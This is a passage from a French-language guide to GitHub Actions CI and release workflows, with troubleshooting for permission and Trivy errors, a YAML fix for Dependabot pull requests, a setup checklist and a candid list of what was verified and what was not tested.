                      ┌──────────────────────────────────────────────┐
  git push / PR ───►  │ CI (ci.yml)                                  │  secrets : AUCUN
                      │  permissions : contents:read                 │  variables : AUCUNE
                      │  (+ security-events:write sur 2 jobs)        │  jeton : GITHUB_TOKEN (auto)
                      └──────────────────────────────────────────────┘
                      ┌──────────────────────────────────────────────┐
  git push v1.0.0 ──► │ Release (release.yml)                        │  secrets : AUCUN à créer
                      │  permissions : contents:read, packages:write │  variables : AUCUNE
                      │  → pousse sur ghcr.io avec GITHUB_TOKEN      │  jeton : GITHUB_TOKEN (auto)
                      └──────────────────────────────────────────────┘
                      ┌──────────────────────────────────────────────┐
   (optionnel)        │ Deploy (section 5.3, à ajouter par toi)      │  environnement : production
                      │  → SSH vers ton serveur                      │  secrets : DEPLOY_SSH_KEY,
                      └──────────────────────────────────────────────┘             DEPLOY_KNOWN_HOSTS
                                                                       variables : DEPLOY_HOST, DEPLOY_USER
```

---

## 9. Dépannage

### 9.1 Tableau des erreurs courantes

| Message / symptôme | Cause | Solution |
|---|---|---|
| `Resource not accessible by integration` (étape *upload-sarif*) | Le jeton n'a pas `security-events: write` : PR de **fork**, PR de **Dependabot**, ou dépôt **privé** sans Advanced Security | Section 10 (correctif) ; ou supprime les étapes `upload-sarif` (les portes de qualité continuent de marcher) |
| `denied: permission_denied: write_package` ou `installation not allowed to Create organization package` (push GHCR) | `packages: write` bloqué par l'organisation, ou paquet existant non relié au dépôt | `Settings` de l'organisation → *Actions → General* : autoriser ; ou, dans le paquet, `Package settings → Manage Actions access → Add repository` (rôle *Write*) |
| `unauthorized` / `denied` en tirant l'image | Paquet **privé** | Rends le paquet public (étape 8) ou fais `docker login ghcr.io` avec un token `read:packages` |
| `repository name must be lowercase` | Majuscules dans le nom d'utilisateur/de dépôt | Déjà géré : le workflow met le nom en minuscules (`${GITHUB_REPOSITORY,,}`) |
| Un secret est **vide** dans le run | PR de fork ou de Dependabot ; secret créé dans le mauvais endroit ; faute de frappe dans le nom | Section 4.5 ; vérifie `gh secret list` |
| Job « *Expected — Waiting for status to be reported* » qui ne finit jamais | Un check requis a été renommé / n'existe plus | Mets à jour la liste des checks requis (étape 6) |
| `TOOMANYREQUESTS` pendant Trivy | Limitation de débit du registre qui héberge la base de vulnérabilités | Relance ; ou utilise un miroir via `TRIVY_DB_REPOSITORY` (variable d'environnement de l'étape) |
| Les checks n'apparaissent pas dans la liste de protection de branche | Ils n'ont jamais tourné (ou pas dans les 7 derniers jours) | Lance la CI d'abord (étape 5) |
| `Context access might be invalid: …` (avertissement de ton éditeur) | Il ne connaît pas un secret/une variable | Sans gravité si la valeur existe côté GitHub |
| La CI ne démarre pas | Actions désactivées ou YAML invalide | `Settings → Actions → General` ; valide avec `actionlint` |

### 9.2 Les jobs `Image · …` sont rouges à cause de Trivy

1. Ouvre le job → étape **« Trivy image (porte de qualité…) »** : le tableau liste `Library`, `Vulnerability`, `Installed Version`, **`Fixed Version`**.
2. **Mets à jour** : reconstruis avec une image de base à jour (change le tag dans `api/Dockerfile` / `web/Dockerfile`, ou attends la PR de Dependabot), ou monte la version de la dépendance npm.
3. **Pas de correctif possible** ? Ce cas est déjà ignoré (`--ignore-unfixed`). S'il reste bloquant et que tu as **analysé** que ce n'est pas exploitable : ajoute une exception **datée** dans `.trivyignore` :
   ```
   CVE-XXXX-YYYY exp:2027-03-31   # justification : fonction vulnérable non appelée (voir issue #12)
   ```
4. Relance : `Actions → le run → Re-run failed jobs`.

---

## 10. ⚠️ Correctif connu à appliquer à `ci.yml` (trouvé en relisant pour ce guide)

**Problème.** GitHub donne aux exécutions déclenchées par **Dependabot** un `GITHUB_TOKEN` en **lecture seule**, même si le YAML demande `security-events: write`. Or `.github/dependabot.yml` ouvre des PR chaque semaine : l'étape *« Publier le rapport dans l'onglet Security »* échouerait sur ces PR, car la condition actuelle ne protège que les **forks**. (Sans gravité pour la sécurité, mais ça mettrait les PR de Dependabot en rouge.)

**Correctif.** Dans `.github/workflows/ci.yml`, il y a **deux** étapes *Publier le rapport dans l'onglet Security* (une dans `trivy-repo`, une dans `images`). Dans chacune, remplace la ligne `if:` :

```yaml
# AVANT
if: always() && (github.event_name != 'pull_request' || github.event.pull_request.head.repo.fork == false)

# APRÈS
if: always() && (github.event_name != 'pull_request' || (github.event.pull_request.head.repo.fork == false && github.actor != 'dependabot[bot]'))
```

**Si ton dépôt est privé** (avec GitHub Advanced Security), ajoute aussi `actions: read` aux permissions des jobs `trivy-repo` et `images` (nécessaire à l'envoi SARIF sur les dépôts privés) :

```yaml
    permissions:
      contents: read
      actions: read          # ← à ajouter (dépôt privé uniquement)
      security-events: write
```

Vérifie ensuite la syntaxe : `actionlint .github/workflows/*.yml` (outil gratuit) ou simplement relance la CI.

---

## 11. Check-list finale (imprime-la)

**Réglages GitHub**
- [ ] Dépôt créé et code poussé sur `main`
- [ ] `Settings → Actions → General` : actions autorisées
- [ ] `Settings → Actions → General → Workflow permissions` : **lecture seule**
- [ ] `Settings → Advanced Security` : Dependabot alerts + security updates + Secret scanning + **Push protection**
- [ ] Premier run de **CI** lancé et analysé (étape 5)
- [ ] Protection de `main` avec les **6 checks** requis (étape 6)
- [ ] Correctif Dependabot de la section 10 appliqué
- [ ] Tag `v1.0.0` poussé, run **Release** vert
- [ ] Visibilité du paquet GHCR réglée (public/privé), `docker pull` testé
- [ ] Placeholders remplacés (`<VOTRE-UTILISATEUR>`, `<VOTRE NOM>`)

**Secrets / variables / environnements**
- [ ] Je sais que **je n'ai rien à créer** pour la CI et la release livrées
- [ ] (Si déploiement) environnement `production` avec relecteurs, secrets et variables d'environnement créés
- [ ] Aucun secret dans le code, dans `.env` commité, ni dans une image

**Commandes utiles**
```bash
gh run list --limit 5            # derniers runs
gh run watch                     # suivre le run en cours
gh run view --log-failed         # logs des étapes en échec
gh workflow run ci.yml           # lancer la CI à la main
gh secret list ; gh variable list
```

---

### Pour finir : ce qui est vérifié et ce qui ne l'est pas

- **Vérifié** : la liste des valeurs lues par les workflows (section 2) est tirée d'un relevé automatique des fichiers ; les noms des 6 checks (section 3, étape 6) sont les `name:` réels des jobs ; la syntaxe des workflows a été validée avec `actionlint`.
- **Non testé** : le job de déploiement SSH (5.3) et la variante Docker Hub (6.1) sont des **exemples à adapter**, non exécutés. Les chemins de menus GitHub sont donnés de mémoire et peuvent avoir légèrement changé de libellé.
- **Écart connu** : le défaut Dependabot de la section 10 existe dans le zip précédemment livré ; ce guide donne le correctif exact.